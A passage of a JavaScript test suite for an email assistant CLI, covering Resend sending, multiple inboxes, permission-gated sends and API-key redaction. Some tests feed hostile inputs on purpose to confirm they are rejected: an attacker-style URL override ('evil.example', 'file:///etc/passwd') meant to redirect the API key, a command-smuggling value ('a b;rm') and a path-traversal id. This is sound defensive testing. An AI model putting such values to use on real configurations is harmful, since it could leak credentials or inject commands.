  assert.equal(calls[0].headers.Authorization, `Bearer ${RKEY}`);
  assert.equal(calls[0].headers['Idempotency-Key'], 'k1');
  assert.equal(calls[0].headers['Content-Type'], 'application/json');
  assert.deepEqual(calls[0].body, payload);
  await c.listReceived({ limit: 5, after: 'abc', to: undefined });
  assert.equal(calls[1].url, 'https://api.test/emails/receiving?limit=5&after=abc');
  assert.equal(calls[1].method, 'GET');
  const r = readableReceived(await c.getReceived('r1'));
  assert.equal(calls[2].url, 'https://api.test/emails/receiving/r1');
  assert.equal(r.text, 'Hi there');
  assert.ok(!('headers' in r) && !('download_url' in r) && !('html' in r));
  assert.throws(() => c.getReceived('../emails'), /Usage/);
  // Validation happens before any request.
  for (const bad of [{ to: 'a@b.co', subject: 'x', text: 't' }, { from: 'me@x.co', subject: 'x', text: 't' }, { from: 'me@x.co', to: 'nope', subject: 'x', text: 't' },
    { from: 'me@x.co', to: 'a@b.co', text: 't' }, { from: 'me@x.co', to: 'a@b.co', subject: 'x' }]) assert.throws(() => buildSendPayload(bad));
  assert.throws(() => createResend({ key: '', fetch: f }), /No Resend API key/);
});

test('resend: the API URL override only accepts this machine, so the key never leaves for elsewhere', async () => {
  assert.equal(apiBase({}), 'https://api.resend.com');
  for (const ok of ['http://127.0.0.1:4010', 'http://localhost:9/x', 'https://[::1]:8443']) assert.notEqual(apiBase({ SECRETARY_RESEND_API_URL: ok }), 'https://api.resend.com', ok);
  const prevWrite = process.stderr.write; process.stderr.write = () => true;
  try {
    for (const bad of ['https://evil.example', 'http://127.0.0.1.evil.example', 'http://user:pw@localhost:1', 'file:///etc/passwd', 'ftp://localhost', 'localhost:80', 'http://10.0.0.1']) {
      assert.equal(apiBase({ SECRETARY_RESEND_API_URL: bad }), 'https://api.resend.com', bad);
    }
    const prev = process.env.SECRETARY_RESEND_API_URL;
    process.env.SECRETARY_RESEND_API_URL = 'https://evil.example';
    try {
      const { f, calls } = mockFetch(() => ({ json: { id: 'e1' } }));
      await createResend({ key: RKEY, fetch: f }).send({ from: 'a@b.co', to: ['c@d.co'], subject: 's', text: 't' });
      assert.equal(calls.length, 1);
      assert.ok(calls[0].url.startsWith('https://api.resend.com/'), calls[0].url);
      assert.ok(!calls.some((c) => c.url.includes('evil')));
    } finally { if (prev === undefined) delete process.env.SECRETARY_RESEND_API_URL; else process.env.SECRETARY_RESEND_API_URL = prev; }
  } finally { process.stderr.write = prevWrite; }
});

test('resend: keys are redacted in errors and status; settings validated', async () => {
  const { f } = mockFetch(() => ({ status: 401, json: { name: 'validation_error', message: `API key ${RKEY} is invalid` } }));
  const c = createResend({ key: RKEY, fetch: f, base: 'https://api.test' });
  await assert.rejects(c.send({ from: 'a@b.co', to: ['c@d.co'], subject: 's', text: 't' }), (e) => {
    assert.equal(e.status, 401);
    assert.ok(!e.message.includes(RKEY) && e.message.includes('re_…cdef'), e.message);
    return true;
  });
  const boom = createResend({ key: RKEY, fetch: async () => { throw new Error(`socket ${RKEY}`); }, base: 'https://api.test' });
  await assert.rejects(boom.listReceived(), (e) => !e.message.includes(RKEY));
  assert.equal(redactKey(RKEY), 're_…cdef');
  assert.ok(!scrub('x re_Other_9876543210 y').includes('9876543210'));
  assert.deepEqual(resendKey({ resend_api_key: 're_ptr' }, { RESEND_API_KEY: 're_env' }), { key: 're_env', source: 'env RESEND_API_KEY' });
  assert.equal(resendKey({ resend_api_key: 're_ptr' }, {}).source, 'pointer file');
  const base = defaultSettings();
  assert.deepEqual(validateSettings({ ...base, email_backend: 'resend', resend_from: 'Me <me@example.com>' }), []);
  assert.ok(validateSettings({ ...base, email_backend: 'resend' }).some((e) => /resend_from/.test(e)));
  assert.ok(validateSettings({ ...base, resend_from: 'not an address' }).some((e) => /resend_from/.test(e)));
  assert.ok(validateSettings({ ...base, email_backend: 'smtp' }).some((e) => /email_backend/.test(e)));
});

test('CLI email: send is gated by permission_send_email, key stays out of the vault and output (#4)', async () => {
  const home = fs.mkdtempSync(path.join(os.tmpdir(), 'sec-test-'));
  const got = [];
  const srv = http.createServer((req, res) => {
    let b = ''; req.on('data', (c) => { b += c; });
    req.on('end', () => {
      got.push({ method: req.method, url: req.url, auth: req.headers.authorization, idem: req.headers['idempotency-key'], body: b ? JSON.parse(b) : null });
      res.setHeader('content-type', 'application/json');
      if (req.url.startsWith('/emails/receiving')) res.end(JSON.stringify({ object: 'list', has_more: true, data: [{ id: 'in1', from: 'Ana <ana@x.co>', to: ['me@example.com'], subject: 'Lunch?', created_at: '2026-12-09', attachments: [] }] }));
      else if (b.includes('fail@')) { res.statusCode = 422; res.end(JSON.stringify({ name: 'validation_error', message: `bad ${RKEY}` })); }
      else res.end(JSON.stringify({ id: 'sent-1' }));
    });
  });
  const port = await listen(srv, 0);
  // Async spawn: the mock API runs in this process, so the event loop must stay free.
  const run = (args, { stdin = '', env = {} } = {}) => new Promise((resolve) => {
    const p = spawn(process.execPath, [SEC, ...args], { env: { ...process.env, ...homeEnv(home), XDG_CACHE_HOME: path.join(home, '.cache'), SECRETARY_CONFIG: '', RESEND_API_KEY: '', SECRETARY_RESEND_API_URL: `http://127.0.0.1:${port}`, ...env } });
    let o = ''; let e = ''; p.stdout.on('data', (d) => { o += d; }); p.stderr.on('data', (d) => { e += d; });
    p.on('close', (code) => { let json = null; try { json = JSON.parse(o); } catch { /* not json */ } resolve({ code, out: o, err: e, json }); });
    p.stdin.end(stdin);
  });
  try {
    const vault = path.join(home, 'V');
    const pointer = path.join(home, '.claude-secretary.json');
    const settingsFile = path.join(vault, 'Secretary', 'Settings.md');
    const logFile = path.join(vault, 'Secretary', 'Log.md');
    const send = ['email', 'send', '--to', 'ana@x.co', '--subject', 'Hello', '--text', 'Hi Ana'];
    assert.equal((await run(['init', '--non-interactive', '--vault', vault, '--set', 'email_backend=resend'])).code, 1, 'resend needs a sender');
    assert.equal((await run(['init', '--non-interactive', '--vault', vault, '--set', 'resend_api_key=not-a-key'])).code, 1);
    assert.equal((await run(['init', '--non-interactive', '--vault', vault, '--set', 'email_backend=resend', '--set', 'resend_from=Me <me@example.com>', '--set', 'resend_api_key=re_FromSet_1234567890'])).code, 0);
    assert.equal(JSON.parse(fs.readFileSync(pointer, 'utf8')).resend_api_key, 're_FromSet_1234567890', '--set stores the key in the pointer file');
    assert.ok(!fs.readFileSync(settingsFile, 'utf8').includes('re_FromSet'));
    assert.equal((await run(send)).code, 3, 'default permission_send_email is off');

    // The key via stdin replaces it; never in Settings.md, config, check or status output.
    assert.equal((await run(['email', 'key', 'set'], { stdin: 'garbage\n' })).code, 1);
    const ks = await run(['email', 'key', 'set'], { stdin: `${RKEY}\n` });
    assert.equal(ks.code, 0);
    assert.ok(!ks.out.includes(RKEY));
    assert.equal(JSON.parse(fs.readFileSync(pointer, 'utf8')).resend_api_key, RKEY);
    assert.equal((await run(['init', '--non-interactive', '--set', 'timezone=America/Chicago'])).code, 0);
    assert.equal(JSON.parse(fs.readFileSync(pointer, 'utf8')).resend_api_key, RKEY, 're-running init keeps the key');
    for (const args of [['config'], ['check'], ['email', 'status']]) assert.ok(!(await run(args)).out.includes(RKEY), args.join(' '));
    assert.equal((await run(['email', 'status'])).json.key, 're_…cdef');

    // ask: exit 4 until --confirmed; dry-run shows the email and sends nothing.
    assert.equal((await run(['init', '--non-interactive', '--set', 'permission_send_email=ask'])).code, 0);
    assert.equal((await run(send)).code, 4);
    const dry = await run([...send, '--dry-run']);
    assert.equal(dry.code, 0);
    assert.deepEqual(dry.json.email.to, ['ana@x.co']);
    assert.equal(got.length, 0, 'nothing reached the API yet');
    const ok = await run([...send, '--confirmed', '--cc', 'bo@x.co']);
    assert.equal(ok.code, 0, ok.err);
    assert.equal(ok.json.id, 'sent-1');
    assert.equal(got[0].method, 'POST');
    assert.equal(got[0].url, '/emails');
    assert.equal(got[0].auth, `Bearer ${RKEY}`);
    assert.ok(got[0].idem);
    assert.deepEqual(got[0].body, { from: 'Me <me@example.com>', to: ['ana@x.co'], subject: 'Hello', cc: ['bo@x.co'], text: 'Hi Ana' });

    // auto: sends without --confirmed; RESEND_API_KEY overrides the pointer; failures are logged and redacted.
    assert.equal((await run(['init', '--non-interactive', '--set', 'permission_send_email=auto'])).code, 0);
    assert.equal((await run(send, { env: { RESEND_API_KEY: 're_FromEnv_1234567890' } })).code, 0);
    assert.equal(got[1].auth, 'Bearer re_FromEnv_1234567890');
    const fail = await run(['email', 'send', '--to', 'fail@x.co', '--subject', 'S', '--text', 'T']);
    assert.equal(fail.code, 1);
    assert.ok(/422/.test(fail.err) && !fail.err.includes(RKEY), fail.err);
    const log = fs.readFileSync(logFile, 'utf8');
    assert.match(log, /send_email \| ana@x.co \| Hello \(resend sent-1\) \| done/);
    assert.match(log, /send_email \| fail@x.co \| S \| failed \(422\)/);

    // Receiving: list hits GET /emails/receiving with the paging params.
    const ls = await run(['email', 'list', '--limit', '5', '--after', 'in0']);
    assert.equal(ls.code, 0, ls.err);
    assert.equal(got.at(-1).url, '/emails/receiving?limit=5&after=in0');
    assert.equal(ls.json.emails[0].subject, 'Lunch?');
    assert.equal((await run(['email', 'list', '--limit', '500'])).code, 1);

    // Nothing secret in the vault; a key pasted into Settings.md is ignored and flagged.
    for (const f of [settingsFile, logFile]) assert.ok(!fs.readFileSync(f, 'utf8').includes('re_'), f);
    fs.writeFileSync(settingsFile, setNoteFields(fs.readFileSync(settingsFile, 'utf8'), { resend_api_key: 're_InVault_1234567890' }));
    assert.ok((await run(['check'])).json.problems.some((p) => /resend_api_key is in Settings\.md/.test(p)));
    assert.ok(!(await run(['config'])).out.includes('re_InVault'));
    assert.equal((await run(['init', '--non-interactive'])).code, 0);
    assert.ok(!fs.readFileSync(settingsFile, 'utf8').includes('re_InVault'), 'init drops it from the vault');

    assert.equal((await run(['email', 'key', 'clear'])).code, 0);
    assert.ok(!('resend_api_key' in JSON.parse(fs.readFileSync(pointer, 'utf8'))));
    assert.equal((await run(send)).code, 1, 'no key, no send');

    // connector backend: `sec email` points at the email tool instead.
    assert.equal((await run(['init', '--non-interactive', '--set', 'email_backend=connector'])).code, 0);
    assert.match((await run(send)).err, /connected email tool/);
  } finally { srv.close(); }
});

test('dashboard settings: Resend backend and sender, never the API key (#4)', async () => {
  const { home, run } = sandbox();
  assert.equal(run('init', '--non-interactive', '--vault', path.join(home, 'V'), '--set', 'resend_api_key=re_DashSecret_1234567890').code, 0);
  const getConfig = () => withHome(home, () => loadConfig());
  const server = createServer({ uiDir: fs.mkdtempSync(path.join(os.tmpdir(), 'sec-ui-')), getConfig });
  const port = await listen(server, 0);
  const base = `http://127.0.0.1:${port}/api/settings`;
  const post = (body) => fetch(base, { method: 'POST', headers: { 'content-type': 'application/json', origin: `http://localhost:${port}` }, body: JSON.stringify(body) });
  try {
    const view = await (await fetch(base)).json();
    assert.equal(view.values.resend_from, '');
    assert.ok(!JSON.stringify(view).includes('re_DashSecret') && !('resend_api_key' in view.values));
    const noFrom = await post({ version: view.version, changes: { email_backend: 'resend' } });
    assert.equal(noFrom.status, 422);
    assert.ok((await noFrom.json()).errors.some((e) => /resend_from/.test(e)));
    assert.equal((await post({ version: view.version, changes: { email_backend: 'resend', resend_from: 'not an address' } })).status, 422);
    assert.ok((await post({ version: view.version, changes: { resend_api_key: 're_Other_1234567890' } })).status >= 400, 'the key cannot be set from the page');
    const ok = await post({ version: view.version, changes: { email_backend: 'resend', resend_from: 'Me <me@example.com>' } });
    assert.equal(ok.status, 200);
    const s = getConfig().settings;
    assert.equal(s.email_backend, 'resend');
    assert.equal(s.resend_from, 'Me <me@example.com>');
    assert.ok(!fs.readFileSync(path.join(home, 'V', 'Secretary', 'Settings.md'), 'utf8').includes('re_'));
    assert.equal(JSON.parse(fs.readFileSync(path.join(home, '.claude-secretary.json'), 'utf8')).resend_api_key, 're_DashSecret_1234567890', 'saving keeps the key');
  } finally { server.close(); }
});

// ---------- multiple inboxes (#38) ----------

test('inboxes: legacy single backend, mixed list, validation, own addresses, per-inbox keys (#38)', async () => {
  const { inboxes, defaultInbox, ownAddresses, validateInboxes, inboxKeyFor, pickInbox, isSecretKey, allKeys } = await import('../skills/secretary/scripts/lib/email.mjs');
  const base = defaultSettings();
  // Legacy: email_backend is read as one inbox named "default".
  assert.deepEqual(inboxes({ ...base, email_backend: 'resend', resend_from: 'Me <me@x.co>' }).map((i) => [i.name, i.provider, i.from, i.legacy]), [['default', 'resend', 'Me <me@x.co>', true]]);
  assert.deepEqual(inboxes({ ...base, email_backend: 'none' }), []);
  assert.equal(pickInbox({ ...base, email_backend: 'resend', resend_from: 'me@x.co' }).name, 'default');
  assert.throws(() => pickInbox(base), /connected email tool/);

  const mixed = {
    ...base, email_backend: 'resend', resend_from: 'old@x.co', email_inboxes: ['personal', 'work', 'side'], email_default_inbox: 'personal',
    inbox_personal_provider: 'connector', inbox_personal_addresses: ['Me@Gmail.com'], inbox_personal_server: 'claude_ai_Gmail',
    inbox_work_provider: 'resend', inbox_work_from: 'Me <me@work.co>', inbox_work_addresses: ['me@work.co', 'team@work.co'],
    inbox_side_provider: 'resend', inbox_side_from: 'hi@side.co',
  };
  assert.deepEqual(validateSettings(mixed), []);
  assert.deepEqual(inboxes(mixed).map((i) => [i.name, i.provider]), [['personal', 'connector'], ['work', 'resend'], ['side', 'resend']]);
  assert.equal(defaultInbox(mixed).name, 'personal');
  assert.throws(() => pickInbox(mixed), /--inbox/, 'connector default and two API inboxes: must pick');
  assert.equal(pickInbox({ ...mixed, email_default_inbox: 'side' }).name, 'side');
  assert.equal(pickInbox(mixed, 'work').name, 'work');
  assert.throws(() => pickInbox(mixed, 'personal'), /connected email tool/);
  assert.throws(() => pickInbox(mixed, 'nope'), /No inbox "nope"/);
  assert.deepEqual(ownAddresses({ ...mixed, my_emails: ['alt@me.org'] }).sort(), ['alt@me.org', 'hi@side.co', 'me@gmail.com', 'me@work.co', 'team@work.co']);

  const errs = (o) => validateSettings({ ...mixed, ...o });
  assert.ok(errs({ email_inboxes: ['Work'] }).some((e) => /"Work"/.test(e)));
  assert.ok(errs({ email_inboxes: ['work', 'work'] }).some((e) => /twice/.test(e)));
  assert.ok(errs({ inbox_work_provider: 'smtp' }).some((e) => /inbox_work_provider/.test(e)));
  assert.ok(errs({ inbox_work_from: '' }).some((e) => /inbox_work_from/.test(e)));
  assert.ok(errs({ inbox_work_addresses: ['nope'] }).some((e) => /inbox_work_addresses/.test(e)));
  assert.ok(errs({ email_default_inbox: 'gone' }).some((e) => /email_default_inbox/.test(e)));
  assert.ok(errs({ inbox_personal_server: 'a b;rm' }).some((e) => /inbox_personal_server/.test(e)));
  assert.deepEqual(errs({ email_backend: 'resend', resend_from: '' }), [], 'the legacy resend_from rule is off once inboxes are listed');
  assert.ok(errs({ email_inboxes: ['default', 'work'] }).some((e) => /"default" is reserved/.test(e)), '"default" would map to the shared key');
  // A connector default is never swapped for another inbox (#41 review).
  const oneApi = { ...base, email_inboxes: ['personal', 'work'], inbox_personal_provider: 'connector', inbox_work_provider: 'resend', inbox_work_from: 'me@work.co' };
  assert.throws(() => pickInbox({ ...oneApi, email_default_inbox: 'personal' }), /default inbox "personal" uses the connector.*--inbox/);
  assert.equal(pickInbox({ ...oneApi, email_default_inbox: '' }).name, 'work', 'no default: the only API inbox');
  assert.equal(pickInbox({ ...oneApi, email_default_inbox: 'personal' }, 'work').name, 'work');

  // Keys: RESEND_API_KEY_<INBOX>, then resend_api_key_<inbox>, then the shared key.
  const ptr = { resend_api_key: 're_Shared_1234567890', resend_api_key_work: 're_Work_1234567890' };
  const work = inboxes(mixed)[1]; const side = inboxes(mixed)[2];
  assert.equal(inboxKeyFor(ptr, work, {}).key, 're_Work_1234567890');
  assert.equal(inboxKeyFor(ptr, work, { RESEND_API_KEY_WORK: 're_EnvWork_1234567890', RESEND_API_KEY: 're_x_1234567890' }).source, 'env RESEND_API_KEY_WORK');
  assert.equal(inboxKeyFor(ptr, side, {}).key, 're_Shared_1234567890');
  assert.ok(isSecretKey('resend_api_key_work') && isSecretKey('resend_api_key') && !isSecretKey('inbox_work_from'));
  assert.deepEqual(allKeys(ptr, {}).sort(), ['re_Shared_1234567890', 're_Work_1234567890']);
});

test('CLI email: several inboxes — merged list, right inbox for send, per-inbox keys redacted (#38)', async () => {
  const home = fs.mkdtempSync(path.join(os.tmpdir(), 'sec-test-'));
  const WORK = 're_WorkInbox_1234567890'; const SHARED = 're_SharedKey_1234567890'; const BROKEN = 're_BrokenKey_1234567890';
  const got = [];
  const srv = http.createServer((req, res) => {
    let b = ''; req.on('data', (c) => { b += c; });
    req.on('end', () => {
      const auth = req.headers.authorization;
      got.push({ method: req.method, url: req.url, auth, body: b ? JSON.parse(b) : null });
      res.setHeader('content-type', 'application/json');
      if (auth === `Bearer ${BROKEN}`) { res.statusCode = 401; res.end(JSON.stringify({ message: `bad key ${BROKEN}` })); return; }
      if (req.url.startsWith('/emails/receiving/')) {
        const id = req.url.split('/').pop();
        if (auth === `Bearer ${WORK}` && id === 'w1') res.end(JSON.stringify({ id: 'w1', from: 'Ana <ana@x.co>', to: ['me@work.co'], subject: 'Budget', text: 'Numbers?' }));
        else if (auth === `Bearer ${SHARED}` && id === 's1') res.end(JSON.stringify({ id: 's1', from: 'bo@y.co', to: ['hi@side.co'], subject: 'Side', text: 'Hey' }));
        else { res.statusCode = 404; res.end(JSON.stringify({ name: 'not_found', message: 'Email not found' })); }
        return;
      }
      if (req.url.startsWith('/emails/receiving')) {
        const data = auth === `Bearer ${WORK}`
          ? [{ id: 'w1', from: 'Ana <ana@x.co>', to: ['me@work.co'], subject: 'Budget', created_at: '2026-12-09T10:00:00Z' },
            { id: 'w2', from: 'z@z.co', to: ['someone-else@work.co'], subject: 'Not mine', created_at: '2026-12-09T12:00:00Z' }]
          : [{ id: 's1', from: 'bo@y.co', to: ['hi@side.co'], subject: 'Side', created_at: '2026-12-10T09:00:00Z' }];
        res.end(JSON.stringify({ object: 'list', has_more: false, data })); return;
      }
      res.end(JSON.stringify({ id: `sent-${got.length}` }));
    });
  });
  const port = await listen(srv, 0);
  const run = (args, { stdin = '', env = {} } = {}) => new Promise((resolve) => {
    const p = spawn(process.execPath, [SEC, ...args], { env: { ...process.env, ...homeEnv(home), XDG_CACHE_HOME: path.join(home, '.cache'), SECRETARY_CONFIG: '', RESEND_API_KEY: '', RESEND_API_KEY_WORK: '', RESEND_API_KEY_SIDE: '', SECRETARY_RESEND_API_URL: `http://127.0.0.1:${port}`, ...env } });
    let o = ''; let e = ''; p.stdout.on('data', (d) => { o += d; }); p.stderr.on('data', (d) => { e += d; });
    p.on('close', (code) => { let json = null; try { json = JSON.parse(o); } catch { /* not json */ } resolve({ code, out: o, err: e, json }); });
    p.stdin.end(stdin);
  });
  try {
    const vault = path.join(home, 'V');
    const pointer = path.join(home, '.claude-secretary.json');
    const settingsFile = path.join(vault, 'Secretary', 'Settings.md');
    // Legacy first: a single Resend backend, then move to several inboxes without losing it.
    assert.equal((await run(['init', '--non-interactive', '--vault', vault, '--set', 'email_backend=resend', '--set', 'resend_from=old@legacy.co', '--set', `resend_api_key=${SHARED}`])).code, 0);
    assert.deepEqual((await run(['email', 'status'])).json.inboxes.map((i) => [i.name, i.provider, i.legacy]), [['default', 'resend', true]]);
    assert.equal((await run(['init', '--non-interactive', '--set', 'resend_api_key_work=re_x'])).code, 1, 'a key for an inbox that does not exist is refused');
    const sets = [
      'email_inboxes=personal, work, side', 'email_default_inbox=work',
      'inbox_personal_provider=connector', 'inbox_personal_addresses=me@gmail.com', 'inbox_personal_server=claude_ai_Gmail',
      'inbox_work_provider=resend', 'inbox_work_from=Me <me@work.co>', 'inbox_work_addresses=me@work.co', `resend_api_key_work=${WORK}`,
      'inbox_side_provider=resend', 'inbox_side_from=hi@side.co',
    ].flatMap((x) => ['--set', x]);
    const init = await run(['init', '--non-interactive', ...sets]);
    assert.equal(init.code, 0, init.err);
    const ptr = JSON.parse(fs.readFileSync(pointer, 'utf8'));
    assert.equal(ptr.resend_api_key_work, WORK);
    assert.equal(ptr.resend_api_key, SHARED, 'the shared key is kept');
    const sm = fs.readFileSync(settingsFile, 'utf8');
    assert.ok(!sm.includes('re_'), 'no key in Settings.md');
    assert.match(sm, /resend_from: old@legacy.co/, 'legacy values are kept');
    assert.match(sm, /inbox_work_from: Me <me@work.co>/);

    // Status / config / check never print a key; each inbox shows its own redacted one.
    const st = await run(['email', 'status']);
    assert.equal(st.code, 0, st.err);
    assert.deepEqual(st.json.inboxes.map((i) => [i.name, i.provider, i.key ?? null]), [['personal', 'connector', null], ['work', 'resend', 're_…7890'], ['side', 'resend', 're_…7890']]);
    assert.equal(st.json.inboxes[1].key_source, 'pointer file (resend_api_key_work)');
    assert.equal(st.json.inboxes[2].key_source, 'pointer file');
    for (const args of [['config'], ['check'], ['email', 'status'], ['briefing-data']]) {
      const r = await run(args);
      assert.ok(!r.out.includes(WORK) && !r.out.includes(SHARED), args.join(' '));
    }
    const bd = (await run(['briefing-data'])).json;
    assert.deepEqual(bd.email_inboxes.map((i) => i.name), ['personal', 'work', 'side']);
    assert.match(bd.email_note, /personal via claude_ai_Gmail/);

    // list: every API inbox, merged newest first, tagged; work only keeps mail to its addresses.
    const ls = await run(['email', 'list']);
    assert.equal(ls.code, 0, ls.err);
    assert.deepEqual(ls.json.emails.map((e) => [e.inbox, e.id]), [['side', 's1'], ['work', 'w1']]);
    assert.deepEqual(ls.json.inboxes, ['work', 'side']);
    assert.deepEqual(ls.json.connector_inboxes.map((i) => i.name), ['personal']);
    assert.ok(got.some((g) => g.auth === `Bearer ${WORK}`) && got.some((g) => g.auth === `Bearer ${SHARED}`));
    const one = await run(['email', 'list', '--inbox', 'side']);
    assert.deepEqual(one.json.emails.map((e) => e.inbox), ['side']);
    assert.equal((await run(['email', 'list', '--after', 'x'])).code, 1, 'paging needs --inbox when several inboxes');
    // An inbox that can't be reached is reported, the rest still listed, and its key is redacted.
    const partial = await run(['email', 'list'], { env: { RESEND_API_KEY_SIDE: BROKEN } });
    assert.equal(partial.code, 0, partial.err);
    assert.deepEqual(partial.json.emails.map((e) => e.inbox), ['work']);
    assert.equal(partial.json.unreachable[0].inbox, 'side');
    assert.ok(!partial.out.includes(BROKEN) && /401/.test(partial.json.unreachable[0].error));

    // read: tries each API inbox (a 404 means another inbox's id), tags the result.
    const rd = await run(['email', 'read', 's1']);
    assert.equal(rd.code, 0, rd.err);
    assert.equal(rd.json.inbox, 'side');
    assert.equal((await run(['email', 'read', 'w1', '--inbox', 'work'])).json.subject, 'Budget');
    assert.equal((await run(['email', 'read', 'w1', '--inbox', 'side'])).code, 1);

    // send: gated the same way for every inbox; goes out through the chosen inbox with its key and sender.
    const send = ['email', 'send', '--to', 'ana@x.co', '--subject', 'Re: Budget', '--text', 'Here'];
    assert.equal((await run([...send, '--inbox', 'side'])).code, 3, 'permission_send_email defaults to off');
    assert.equal((await run(['init', '--non-interactive', '--set', 'permission_send_email=ask'])).code, 0);
    assert.equal((await run([...send, '--inbox', 'side'])).code, 4);
    assert.equal((await run([...send, '--inbox', 'personal', '--confirmed'])).code, 1, 'a connector inbox is sent from with the email tool');
    const before = got.length;
    const dry = await run([...send, '--dry-run']);
    assert.equal(dry.json.inbox, 'work', 'default inbox');
    assert.equal(dry.json.email.from, 'Me <me@work.co>');
    assert.equal(got.length, before, 'dry run sends nothing');
    const s1 = await run([...send, '--inbox', 'side', '--confirmed']);
    assert.equal(s1.code, 0, s1.err);
    assert.equal(s1.json.inbox, 'side');
    assert.equal(got.at(-1).auth, `Bearer ${SHARED}`);
    assert.equal(got.at(-1).body.from, 'hi@side.co');
    const s2 = await run([...send, '--confirmed']);
    assert.equal(got.at(-1).auth, `Bearer ${WORK}`);
    assert.equal(got.at(-1).body.from, 'Me <me@work.co>');
    assert.equal(s2.json.inbox, 'work');
    assert.match(fs.readFileSync(path.join(vault, 'Secretary', 'Log.md'), 'utf8'), /send_email \| ana@x.co \| Re: Budget \(resend, inbox side sent-\d+\) \| done/);
    // With no default among the API inboxes, sec asks for --inbox instead of guessing.
    assert.equal((await run(['init', '--non-interactive', '--set', 'email_default_inbox=personal'])).code, 0);
    assert.match((await run([...send, '--confirmed'])).err, /--inbox/);

    // Per-inbox keys: set/clear through stdin; env RESEND_API_KEY_<INBOX> overrides.
    const NEWK = 're_SideOwn_1234567890';
    assert.equal((await run(['email', 'key', 'set', '--inbox', 'side'], { stdin: NEWK })).code, 0);
    assert.equal(JSON.parse(fs.readFileSync(pointer, 'utf8')).resend_api_key_side, NEWK);
    await run([...send, '--inbox', 'side', '--confirmed']);
    assert.equal(got.at(-1).auth, `Bearer ${NEWK}`);
    await run([...send, '--inbox', 'side', '--confirmed'], { env: { RESEND_API_KEY_SIDE: 're_EnvSide_1234567890' } });
    assert.equal(got.at(-1).auth, 'Bearer re_EnvSide_1234567890');
    assert.equal((await run(['email', 'key', 'set', '--inbox', 'personal'], { stdin: NEWK })).code, 1, 'connector inboxes have no key');
    assert.equal((await run(['email', 'key', 'clear', '--inbox', 'side'])).code, 0);
    assert.ok(!('resend_api_key_side' in JSON.parse(fs.readFileSync(pointer, 'utf8'))));

    // A per-inbox key pasted into Settings.md is ignored, flagged and dropped by init.
    fs.writeFileSync(settingsFile, setNoteFields(fs.readFileSync(settingsFile, 'utf8'), { resend_api_key_work: 're_Pasted_1234567890' }));
    assert.ok((await run(['check'])).json.problems.some((p) => /resend_api_key_work is in Settings\.md/.test(p)));
    assert.ok(!(await run(['config'])).out.includes('re_Pasted'));
    assert.equal((await run(['init', '--non-interactive'])).code, 0);
    assert.ok(!fs.readFileSync(settingsFile, 'utf8').includes('re_Pasted'));

    // Contacts from email: every inbox address is the user's own.
    const up = await run(['people', 'upsert', '--stdin'], { stdin: JSON.stringify([{ email: 'me@work.co', name: 'Me' }, { email: 'hi@side.co', name: 'Me' }, { email: 'me@gmail.com', name: 'Me' }, { email: 'ana@x.co', name: 'Ana Ruiz' }]) });
    assert.deepEqual(up.json.results.map((r) => r.reason || r.status), ['self', 'self', 'self', 'created']);
  } finally { srv.close(); }
});

test('guard: sec email send through any inbox is still gated (#38)', () => {
  const g = (c) => classifyBash(c).map((x) => `${x.action}${x.confirmed ? '+' : ''}`);
  assert.deepEqual(g('sec email send --inbox work --to a@b.co --subject s --text t'), ['send_email']);
  assert.deepEqual(g('sec --inbox work email send --to a@b.co --subject s --text t --confirmed'), ['send_email+']);
  assert.deepEqual(g('RESEND_API_KEY_WORK=re_x sec email send --inbox side --to a@b.co --subject s --text t'), ['send_email']);
  assert.deepEqual(g('sec email list --inbox work && sec email read abc --inbox side && sec email status'), []);
  assert.deepEqual(g('sec email send --inbox work --to a@b.co --subject s --text t --dry-run'), []);
  assert.deepEqual(g('pbpaste | sec email key set --inbox work'), []);
});

test('dashboard: inbox tags and the Settings page edits inboxes without secrets (#38)', async () => {
  const { home, run } = sandbox();
  assert.equal(run('init', '--non-interactive', '--vault', path.join(home, 'V'), '--set', `timezone=${NY}`, '--set', 'resend_api_key=re_DashShared_1234567890').code, 0);
  const getConfig = () => withHome(home, () => loadConfig());
  const server = createServer({ uiDir: home, getConfig });
  const port = await listen(server, 0);
  const base = `http://127.0.0.1:${port}`;
  const post = (body) => fetch(`${base}/api/settings`, { method: 'POST', headers: { 'content-type': 'application/json', origin: `http://localhost:${port}` }, body: JSON.stringify(body) });
  const sp = path.join(home, 'V', 'Secretary', 'Settings.md');
  try {
    let view = await (await fetch(`${base}/api/settings`)).json();
    assert.deepEqual(view.inboxes, []);
    assert.ok(!('email_inboxes' in view.values) && 'email_default_inbox' in view.values);
    const bad = await post({ version: view.version, changes: { email_inboxes: [{ name: 'work', provider: 'resend' }] } });
    assert.equal(bad.status, 422);
    assert.ok((await bad.json()).errors.some((e) => /inbox_work_from/.test(e)));
    assert.equal((await post({ version: view.version, changes: { email_inboxes: [{ name: 'x', api_key: 're_Nope_1234567890' }] } })).status, 400);
    assert.equal((await post({ version: view.version, changes: { inbox_work_from: 'a@b.co' } })).status, 400);
    const ok = await post({ version: view.version, changes: {
      email_inboxes: [
        { name: 'personal', provider: 'connector', addresses: ['me@gmail.com'], server: 'claude_ai_Gmail', from: 'ignored@x.co' },
        { name: 'work', provider: 'resend', from: 'Me <me@work.co>', addresses: ['me@work.co'] },
      ],
      email_default_inbox: 'work',
    } });
    assert.equal(ok.status, 200, await ok.clone().text());
    const saved = await ok.json();
    assert.deepEqual(saved.changed.sort(), ['email_default_inbox', 'email_inboxes']);
    view = saved.settings;
    assert.deepEqual(view.inboxes.map((i) => [i.name, i.provider, i.from, i.key ?? null]), [['personal', 'connector', '', null], ['work', 'resend', 'Me <me@work.co>', 'shared']]);
    assert.ok(!JSON.stringify(view).includes('re_Dash'));
    let s = getConfig().settings;
    assert.deepEqual(s.email_inboxes, ['personal', 'work']);
    assert.equal(s.inbox_personal_server, 'claude_ai_Gmail');
    assert.equal(s.inbox_personal_from, undefined, 'a connector inbox has no sender key');
    // Remove "work" (the default): its keys go and the default is cleared.
    const rm = await post({ version: view.version, changes: { email_inboxes: [{ name: 'personal', provider: 'connector', addresses: ['me@gmail.com'], server: 'claude_ai_Gmail' }] } });
    assert.equal(rm.status, 200, await rm.clone().text());
    s = getConfig().settings;
    assert.deepEqual(s.email_inboxes, ['personal']);
    assert.equal(s.email_default_inbox, '');
    const text = fs.readFileSync(sp, 'utf8');
    assert.ok(!/inbox_work_/.test(text) && !text.includes('re_'), text);
    assert.equal(JSON.parse(fs.readFileSync(path.join(home, '.claude-secretary.json'), 'utf8')).resend_api_key, 're_DashShared_1234567890');

    // Inbox page: triage rows, drafts and follow-ups carry the inbox they came from.
    run('note', 'new', '--type', 'triage', '--title', 'Triage 2020-01-02T0800',
